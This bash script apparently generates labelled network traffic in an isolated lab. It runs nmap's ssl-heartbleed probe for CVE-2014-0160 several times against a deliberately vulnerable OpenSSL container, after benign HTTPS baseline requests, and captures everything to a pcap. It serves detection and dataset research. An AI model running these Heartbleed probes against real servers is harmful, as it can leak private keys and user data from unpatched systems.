#!/usr/bin/env bash  
# Heartbleed: CVE-2014-0160 probe against victim-tls (secure.corp.lab,  
# 10.10.10.30:443) — a deliberately vulnerable OpenSSL 1.0.1e server.  
# Traffic profile mirrors CIC-DoS style: DNS resolution, benign HTTPS  
# baseline, then repeated ssl-heartbleed probes, all from the attacker  
# container (10.10.1.11). Captured on the host's servers bridge.  
# Isolated lab only: dedicated vulnerable container, bounded run.  
# Usage: ./attacks/heartbleed.sh <prefix> -> captures/<prefix>_heartbleed.pcap  
set -Eeuo pipefail  
  
ROOT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"  
cd "$ROOT_DIR"  
  
prefix="${1:?usage: ./heartbleed.sh <prefix>  e.g. ./heartbleed.sh run1}"  
PCAP_PATH="captures/${prefix}_heartbleed.pcap"  
  
victim_dns="secure.corp.lab"  
victim_ip="10.10.10.30"  
victim_port="443"  
rounds=5          # probe rounds  
probe_pause=4     # seconds between rounds  
  
TCPDUMP_PID=""  
  
cleanup() {  
  trap - EXIT INT TERM  
  if [ -n "$TCPDUMP_PID" ]; then  
    sudo kill -INT "$TCPDUMP_PID" 2>/dev/null || true  
    wait "$TCPDUMP_PID" 2>/dev/null || true  
  fi  
}  
trap cleanup EXIT INT TERM  
  
echo "===== PRE-FLIGHT ====="  
docker compose exec attacker getent hosts "$victim_dns" >/dev/null || { echo "ERROR: $victim_dns does not resolve — check dns container"; exit 1; }  
docker compose exec attacker nmap -Pn -p"$victim_port" "$victim_ip" | grep -q "open" || { echo "ERROR: $victim_ip:$victim_port not reachable"; exit 1; }  
echo "  $victim_dns resolves, $victim_ip:$victim_port open"  
  
BR=$(ip -o -4 addr show | awk '/inet 10\.10\.10\.1\// {print $2}')  
[ -n "$BR" ] || { echo "ERROR: servers bridge (10.10.10.1) not found"; exit 1; }  
echo "  capturing on $BR -> $PCAP_PATH"  
  
echo "===== START CAPTURE ====="  
sudo -v    # prompt for password NOW, in the foreground, before anything else runs  
sudo tcpdump -i "$BR" -nn -s0 -w "$PCAP_PATH" "host $victim_ip" &  
TCPDUMP_PID=$!  
sleep 1    # let tcpdump actually start listening before traffic begins  
  
echo "===== BASELINE: benign HTTPS to $victim_dns ====="  
for i in 1 2 3; do  
  docker compose exec attacker curl -sk -o /dev/null --max-time 5 "https://$victim_dns/" || true  
  sleep 1  
done  
  
echo "===== ATTACK: $rounds ssl-heartbleed rounds ====="  
for i in $(seq "$rounds"); do  
  echo "  round $i/$rounds"  
  docker compose exec attacker nmap -Pn -p"$victim_port" --script ssl-heartbleed --script-timeout 60s "$victim_dns" || true  
  sleep "$probe_pause"  
done  
  
echo "===== STOP CAPTURE ====="  
sudo kill -INT "$TCPDUMP_PID" 2>/dev/null || true  
wait "$TCPDUMP_PID" 2>/dev/null || true  
TCPDUMP_PID=""  
  
echo "===== EVIDENCE ====="  
sha256sum "$PCAP_PATH" | tee "captures/${prefix}_heartbleed.sha256"  
capinfos "$PCAP_PATH" 2>/dev/null | tee "captures/${prefix}_heartbleed.capinfos.txt" || true  
  
echo "done: $PCAP_PATH"  